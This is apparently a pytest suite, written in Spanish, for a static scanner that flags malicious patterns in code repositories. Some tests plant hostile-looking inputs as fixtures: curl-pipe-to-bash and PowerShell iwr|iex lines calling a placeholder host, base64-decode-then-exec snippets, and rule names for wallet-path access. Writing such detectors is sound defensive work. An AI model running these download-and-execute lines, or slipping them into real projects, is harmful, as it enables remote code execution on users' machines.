"""Tests de repo-checker. Ejecutar desde la raíz del proyecto con:  python -m pytest"""

import json
import sys
from pathlib import Path

import pytest

AQUI = Path(__file__).resolve().parent
sys.path.insert(0, str(AQUI.parent))

import repo_checker as rc  # noqa: E402

FIXTURES = AQUI / "fixtures"


def reglas(informe):
    return {h.regla for h in informe.hallazgos}


def niveles_de(informe, regla):
    return {h.nivel for h in informe.hallazgos if h.regla == regla}


# --------------------------------------------------------------------------
# Las tres fixtures
# --------------------------------------------------------------------------

def test_repo_limpio_es_riesgo_bajo_sin_hallazgos():
    inf = rc.analizar(FIXTURES / "repo_limpio")
    assert inf.riesgo == "bajo"
    assert inf.hallazgos == []
    assert inf.archivos_analizados == 3


def test_repo_npm_postinstall_es_riesgo_alto():
    inf = rc.analizar(FIXTURES / "repo_npm_postinstall")
    assert inf.riesgo == "alto"
    r = reglas(inf)
    assert {"NPM-LIFECYCLE", "BASE64-LARGO", "JS-CHILD-PROCESS", "JS-FUNCTION",
            "CODIGO-OCULTO-ESPACIOS", "URL-IP-PUERTO", "RUTAS-CARTERAS",
            "NPM-DEP-EXTERNA"} <= r


def test_npm_lifecycle_detecta_los_tres_scripts_y_escala_curl_sh():
    inf = rc.analizar(FIXTURES / "repo_npm_postinstall")
    lifecycle = {h.evidencia.split('"')[1]: h.nivel for h in inf.hallazgos if h.regla == "NPM-LIFECYCLE"}
    assert lifecycle == {"preinstall": "medio", "postinstall": "medio", "prepare": "alto"}
    # 'start' no es de ciclo de vida y su comando es inocuo: no se reporta
    assert not any("start" in h.evidencia for h in inf.hallazgos if h.regla.startswith("NPM"))


def test_base64_con_ejecucion_dinamica_es_alto():
    inf = rc.analizar(FIXTURES / "repo_npm_postinstall")
    h = next(h for h in inf.hallazgos if h.regla == "BASE64-LARGO")
    assert h.nivel == "alto" and h.archivo == "scripts/setup.js" and h.linea == 6


def test_repo_python_vscode_es_riesgo_alto():
    inf = rc.analizar(FIXTURES / "repo_python_vscode")
    assert inf.riesgo == "alto"
    r = reglas(inf)
    assert {"VSCODE-FOLDEROPEN", "PY-SETUP", "MAKEFILE-PELIGROSO", "GIT-HOOK", "DEVCONTAINER-CMD"} <= r
    assert niveles_de(inf, "VSCODE-FOLDEROPEN") == {"alto"}
    assert niveles_de(inf, "PY-SETUP") == {"alto"}
    assert niveles_de(inf, "GIT-HOOK") == {"medio"}  # .husky: depende de 'prepare'


def test_tasks_json_con_comentarios_y_comas_finales_se_interpreta():
    inf = rc.analizar(FIXTURES / "repo_python_vscode")
    h = next(h for h in inf.hallazgos if h.regla == "VSCODE-FOLDEROPEN")
    assert "preparar-entorno" in h.evidencia  # se ha leído el label => JSONC parseado
    assert h.archivo == ".vscode/tasks.json"


def test_hallazgos_ordenados_de_mas_a_menos_grave():
    inf = rc.analizar(FIXTURES / "repo_npm_postinstall")
    orden = [rc._ORDEN[h.nivel] for h in inf.hallazgos]
    assert orden == sorted(orden, reverse=True)


def test_todos_los_hallazgos_tienen_motivo_y_nivel_valido():
    for nombre in ("repo_npm_postinstall", "repo_python_vscode"):
        for h in rc.analizar(FIXTURES / nombre).hallazgos:
            assert h.nivel in rc.NIVELES
            assert len(h.motivo) > 20


# --------------------------------------------------------------------------
# Casos construidos en carpetas temporales
# --------------------------------------------------------------------------

def test_hooks_y_config_dentro_de_punto_git(tmp_path):
    """Repo enviado como .zip con la carpeta .git: hooks activos y fsmonitor."""
    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    (hooks / "pre-commit.sample").write_text("#!/bin/sh\nexit 0\n")
    (hooks / "post-checkout").write_text("#!/bin/sh\necho inofensivo\n")
    (tmp_path / ".git" / "config").write_text(
        "[core]\n\tfsmonitor = echo inofensivo\n[filter \"lfs2\"]\n\tsmudge = echo x\n")
    inf = rc.analizar(tmp_path)
    hooks_reportados = [h for h in inf.hallazgos if h.regla == "GIT-HOOK"]
    assert [h.archivo for h in hooks_reportados] == [".git/hooks/post-checkout"]  # .sample ignorado
    assert hooks_reportados[0].nivel == "alto"
    evidencias = " ".join(h.evidencia for h in inf.hallazgos if h.regla == "GIT-CONFIG")
    assert "fsmonitor" in evidencias and "filter" in evidencias
    assert inf.riesgo == "alto"


def test_curl_sh_en_script_de_shell(tmp_path):
    (tmp_path / "install.sh").write_text("#!/bin/sh\n# ejemplo\ncurl -fsSL https://example.invalid/x | bash\n")
    inf = rc.analizar(tmp_path)
    h = next(h for h in inf.hallazgos if h.regla == "DESCARGA-Y-EJECUTA")
    assert h.nivel == "alto" and h.linea == 3


def test_powershell_iwr_iex(tmp_path):
    (tmp_path / "setup.ps1").write_text("iwr https://example.invalid/a.ps1 | iex\n")
    assert "DESCARGA-Y-EJECUTA" in reglas(rc.analizar(tmp_path))


def test_python_exec_de_base64_es_alto(tmp_path):
    (tmp_path / "util.py").write_text("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n")
    inf = rc.analizar(tmp_path)
    assert niveles_de(inf, "PY-DECODE-EXEC") == {"alto"}


def test_js_eval_atob_es_alto(tmp_path):
    (tmp_path / "a.js").write_text("eval(atob('Y29uc29sZS5sb2coMSk='));\n")
    inf = rc.analizar(tmp_path)
    assert niveles_de(inf, "JS-DECODE-EXEC") == {"alto"}
    assert "JS-EVAL" in reglas(inf)


def test_setup_py_simple_es_bajo(tmp_path):
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup(name='x', version='1')\n")
    inf = rc.analizar(tmp_path)
    assert inf.riesgo == "bajo"
    assert niveles_de(inf, "PY-SETUP") == {"bajo"}


def test_pyproject_con_backend_local(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[build-system]\nrequires = []\nbuild-backend = "mi_backend"\nbackend-path = ["_build"]\n')
    inf = rc.analizar(tmp_path)
    assert niveles_de(inf, "PY-BACKEND-LOCAL") == {"alto"}
    assert "PY-BACKEND-RARO" in reglas(inf)


def test_pyproject_normal_no_genera_hallazgos(tmp_path):
    (tmp_path / "pyproject.toml").write_text(
        '[build-system]\nrequires = ["setuptools"]\nbuild-backend = "setuptools.build_meta"\n')
    assert rc.analizar(tmp_path).hallazgos == []


def test_makefile_inocuo_es_bajo(tmp_path):
    (tmp_path / "Makefile").write_text("test:\n\tpytest\n")
    inf = rc.analizar(tmp_path)
    assert inf.riesgo == "bajo" and "MAKEFILE" in reglas(inf)


def test_vscode_settings_allow_automatic_tasks(tmp_path):
    (tmp_path / ".vscode").mkdir()
    (tmp_path / ".vscode" / "settings.json").write_text('{ "task.allowAutomaticTasks": "on" }')
    assert niveles_de(rc.analizar(tmp_path), "VSCODE-AUTOTASKS") == {"alto"}


def test_node_modules_incluido_se_avisa_pero_no_se_recorre(tmp_path):
    nm = tmp_path / "node_modules" / "paquete"
    nm.mkdir(parents=True)
    (nm / "index.js").write_text("eval('1')\n")
    inf = rc.analizar(tmp_path)
    assert reglas(inf) == {"NODE-MODULES-INCLUIDO"}
    assert inf.archivos_analizados == 0


def test_linea_muy_larga(tmp_path):
    (tmp_path / "x.js").write_text("var a='" + "ab" * 700 + "';\n")
    assert "LINEA-MUY-LARGA" in reglas(rc.analizar(tmp_path))


def test_jsonc_respeta_barras_dentro_de_cadenas():
    texto = '{ "url": "https://example.invalid/a", // comentario\n "b": [1,2,], }'
    assert rc._carga_jsonc(texto) == {"url": "https://example.invalid/a", "b": [1, 2]}


def test_no_ejecuta_nada(tmp_path, monkeypatch):
    """El análisis no debe lanzar procesos aunque el repo esté lleno de scripts."""
    import os
    import subprocess

    def prohibido(*a, **k):
        raise AssertionError("repo-checker ha intentado ejecutar algo")

    for nombre in ("Popen", "run", "call", "check_call", "check_output"):
        monkeypatch.setattr(subprocess, nombre, prohibido)
    monkeypatch.setattr(os, "system", prohibido)
    monkeypatch.setattr(os, "popen", prohibido)
    for f in ("repo_npm_postinstall", "repo_python_vscode"):
        assert rc.analizar(FIXTURES / f).riesgo == "alto"


# --------------------------------------------------------------------------
# CLI y JSON
# --------------------------------------------------------------------------

@pytest.mark.parametrize("fixture,codigo", [
    ("repo_limpio", 0), ("repo_npm_postinstall", 2), ("repo_python_vscode", 2),
])
def test_cli_codigo_de_salida(fixture, codigo, capsys):
    assert rc.main([str(FIXTURES / fixture), "--sin-color"]) == codigo
    assert "RIESGO" in capsys.readouterr().out


def test_cli_genera_json_valido(tmp_path, capsys):
    destino = tmp_path / "informe.json"
    rc.main([str(FIXTURES / "repo_python_vscode"), "--json", str(destino), "--formato", "json"])
    salida = json.loads(capsys.readouterr().out)
    fichero = json.loads(destino.read_text(encoding="utf-8"))
    assert salida == fichero
    assert fichero["riesgo"] == "alto"
    assert set(fichero["resumen"]) == {"bajo", "medio", "alto"}
    h = fichero["hallazgos"][0]
    assert set(h) == {"regla", "nivel", "archivo", "linea", "motivo", "evidencia", "ocurrencias"}


def test_cli_ruta_inexistente(tmp_path, capsys):
    assert rc.main([str(tmp_path / "no-existe")]) == 3
